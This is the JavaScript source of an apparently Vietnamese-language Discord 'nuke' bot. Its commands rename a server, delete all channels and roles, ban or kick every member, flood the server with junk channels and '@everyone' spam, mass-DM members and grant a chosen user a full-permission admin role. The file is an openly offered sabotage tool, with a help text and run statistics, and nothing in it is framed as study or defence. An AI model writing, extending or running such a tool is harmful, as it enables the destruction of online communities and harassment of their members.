'use strict';

const { Client, GatewayIntentBits, Partials, EmbedBuilder, ActivityType } = require('discord.js');
const config = require('./config');
const { getStatsChannel, setStatsChannel } = require('./state');
const { Run, readLog } = require('./stats');
const actions = require('./actions');

if (!config.token) {
  console.error('[!] Thieu BOT_TOKEN. Tao file .env tu .env.example roi dien token vao.');
  process.exit(1);
}

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
  partials: [Partials.Channel, Partials.Message],
});

const HELP = [
  '**Lenh nuke (prefix `' + config.prefix + '`)**',
  '`!nuke [so_kenh] [so_vong_spam] [ten]` — combo: doi ten server → xoa kenh + role → ban het member → tao kenh rac → spam',
  '`!banall` / `!kickall` — ban / kick toan bo member (giu ban va bot)',
  '`!delchannels` / `!delroles` — xoa het kenh / role thap hon bot',
  '`!spawn 50 nuked` — tao 50 kenh rac',
  '`!spam 20 noi_dung` — spam vao moi kenh',
  '`!admin @user` — tao role full quyen + gan',
  '`!nickall <ten>` / `!dmall <noi_dung>` — doi nick / DM hang loat',
  '`!rename <ten>` / `!icon <url>` — doi ten / avatar server',
  '',
  '**Thong ke**',
  '`!setstats 1234567890123456789` / `!setstats off` — bat/tat kenh bao cao',
  '`!stats 10` — 10 lan chay gan nhat',
].join('\n');

function mentionOf(message) {
  const member = message.mentions.members?.first();
  return member || null;
}

function argsToNumber(value, fallback) {
  const n = parseInt(value, 10);
  return Number.isFinite(n) ? n : fallback;
}

async function reply(message, text) {
  try {
    await message.reply({
      content: String(text).slice(0, 1900),
      allowedMentions: { repliedUser: false, parse: [] },
    });
  } catch (err) {
    console.warn('[reply] khong gui duoc phan hoi');
  }
}

async function finish(client, run, message, summary) {
  const sent = await run.send(client, getStatsChannel());
  const tail = sent ? '' : '\n(chua bat kenh bao cao: `!setstats <id>`)';
  await reply(message, `${summary}\n✅ ${run.ok} · ❌ ${run.fail} · ⏳ ${run.ratelimit} · ${run.seconds()}s${tail}`);
}

client.on('ready', () => {
  console.log(`[ok] ${client.user.tag} online — prefix "${config.prefix}"`);
  client.user.setActivity('!help', { type: ActivityType.Listening });
});

client.on('messageCreate', async (message) => {
  if (!message.guild || message.author.bot) return;
  if (!message.content.startsWith(config.prefix)) return;

  const raw = message.content.slice(config.prefix.length).trim();
  if (!raw) return;

  const parts = raw.split(/\s+/);
  const command = parts[0].toLowerCase();
  const args = parts.slice(1);

  const skipIds = [message.author.id, client.user.id];
  const concurrency = config.concurrency;
  const statsChannel = getStatsChannel();

  try {
    if (command === 'help') {
      await reply(message, HELP);
      return;
    }

    if (command === 'setstats') {
      const value = (args[0] || '').trim();
      if (!value) {
        await reply(message, `Kenh bao cao hien tai: ${statsChannel || '(chua bat)'}`);
        return;
      }
      if (value === 'off' || value === '0') {
        setStatsChannel('');
        await reply(message, 'Da tat bao cao thong ke.');
        return;
      }
      if (!/^\d{5,25}$/.test(value)) {
        await reply(message, 'ID kenh khong hop le. Vi du: `!setstats 1234567890123456789`');
        return;
      }
      setStatsChannel(value);
      await reply(message, `Da bat bao cao vao kenh \`${value}\`.`);
      return;
    }

    if (command === 'stats') {
      const limit = argsToNumber(args[0], 10);
      const rows = readLog(limit);
      if (rows.length === 0) {
        await reply(message, 'Chua co lan chay nao duoc ghi lai.');
        return;
      }
      const lines = rows.map((row) => {
        const when = new Date(row.at).toLocaleString('vi-VN');
        return `• \`${row.action}\` · ${row.seconds}s · ✅${row.ok} ❌${row.fail} ⏳${row.ratelimit} · ${when}`;
      });
      const embed = new EmbedBuilder()
        .setColor(0x5865f2)
        .setTitle(`📈 ${rows.length} lan chay gan nhat`)
        .setDescription(lines.join('\n').slice(0, 3900));
      await message.reply({ embeds: [embed], allowedMentions: { parse: [] } });
      return;
    }

    if (command === 'nuke') {
      const run = new Run('nuke', message.guild, message.author);
      const channelCount = Math.max(1, Math.min(100, argsToNumber(args[0], 10)));
      const spamRounds = Math.max(1, Math.min(50, argsToNumber(args[1], 3)));
      const newName = (args.slice(2).join(' ') || `nuked by ${message.author.username}`).slice(0, 100);

      await reply(message, '💥 Bat dau nuke...');

      await actions.renameGuild(message.guild, run, newName);
      await actions.deleteAllChannels(message.guild, run, { keep: [statsChannel], concurrency });
      await actions.deleteAllRoles(message.guild, run, { concurrency });
      await actions.massAction(message.guild, run, 'ban', { skip: skipIds, concurrency });
      await message.guild.channels.fetch().catch(() => null);
      await actions.spawnChannels(message.guild, run, channelCount, 'nuked', concurrency);
      await actions.spamAll(message.guild, run, spamRounds, `@everyone ${newName}`, concurrency);

      await finish(client, run, message, '💥 Nuke xong.');
      return;
    }

    if (command === 'banall' || command === 'kickall') {
      const run = new Run(command, message.guild, message.author);
      await reply(message, `⏳ Dang ${command === 'banall' ? 'ban' : 'kick'} toan bo member...`);
      await actions.massAction(message.guild, run, command === 'banall' ? 'ban' : 'kick', {
        skip: skipIds,
        concurrency,
      });
      await finish(client, run, message, `Xong \`!${command}\`.`);
      return;
    }

    if (command === 'delchannels') {
      const run = new Run('delchannels', message.guild, message.author);
      await reply(message, '⏳ Dang xoa kenh...');
      await actions.deleteAllChannels(message.guild, run, { keep: [statsChannel], concurrency });
      await finish(client, run, message, 'Xong `!delchannels`.');
      return;
    }

    if (command === 'delroles') {
      const run = new Run('delroles', message.guild, message.author);
      await reply(message, '⏳ Dang xoa role...');
      await actions.deleteAllRoles(message.guild, run, { concurrency });
      await finish(client, run, message, 'Xong `!delroles`.');
      return;
    }

    if (command === 'spawn') {
      const run = new Run('spawn', message.guild, message.author);
      const count = Math.max(1, Math.min(200, argsToNumber(args[0], 50)));
      const baseName = args.slice(1).join(' ') || 'nuked';
      await reply(message, `⏳ Dang tao ${count} kenh...`);
      await actions.spawnChannels(message.guild, run, count, baseName, concurrency);
      await finish(client, run, message, 'Xong `!spawn`.');
      return;
    }

    if (command === 'spam') {
      const run = new Run('spam', message.guild, message.author);
      const rounds = Math.max(1, Math.min(100, argsToNumber(args[0], 5)));
      const content = args.slice(1).join(' ') || 'nuked';
      await reply(message, `⏳ Dang spam ${rounds} vong...`);
      await actions.spamAll(message.guild, run, rounds, content, concurrency);
      await finish(client, run, message, 'Xong `!spam`.');
      return;
    }

    if (command === 'admin') {
      const run = new Run('admin', message.guild, message.author);
      const target = mentionOf(message);
      const role = await actions.createAdminRole(message.guild, run, target);
      await finish(client, run, message, `Da tao role ${role.name} cho ${target ? target.user.tag : 'khong ai'}.`);
      return;
    }

    if (command === 'nickall') {
      const run = new Run('nickall', message.guild, message.author);
      const name = args.join(' ') || 'nuked';
      await reply(message, '⏳ Dang doi nick hang loat...');
      await actions.nickAll(message.guild, run, name, concurrency);
      await finish(client, run, message, 'Xong `!nickall`.');
      return;
    }

    if (command === 'dmall') {
      const run = new Run('dmall', message.guild, message.author);
      const content = args.join(' ') || 'nuked';
      await reply(message, '⏳ Dang gui DM hang loat...');
      await actions.dmAll(message.guild, run, content, concurrency);
      await finish(client, run, message, 'Xong `!dmall`.');
      return;
    }

    if (command === 'rename') {
      const run = new Run('rename', message.guild, message.author);
      const name = args.join(' ');
      if (!name) {
        await reply(message, 'Dung: `!rename <ten moi>`');
        return;
      }
      await actions.renameGuild(message.guild, run, name);
      await finish(client, run, message, 'Xong `!rename`.');
      return;
    }

    if (command === 'icon') {
      const run = new Run('icon', message.guild, message.author);
      const url = args[0];
      if (!url || !/^https?:\/\//i.test(url)) {
        await reply(message, 'Dung: `!icon https://link-anh.png`');
        return;
      }
      await actions.setIcon(message.guild, run, url);
      await finish(client, run, message, 'Xong `!icon`.');
      return;
    }
  } catch (err) {
    const msg = err && err.message ? err.message : 'loi khong xac dinh';
    console.error(`[${command}]`, msg);
    await reply(message, `❌ Loi: ${msg.slice(0, 300)}`);
  }
});

client.on('error', (err) => console.error('[client error]', err.message));

client.login(config.token).catch((err) => {
  console.error('[!] Dang nhap that bai:', err.message);
  process.exit(1);
});
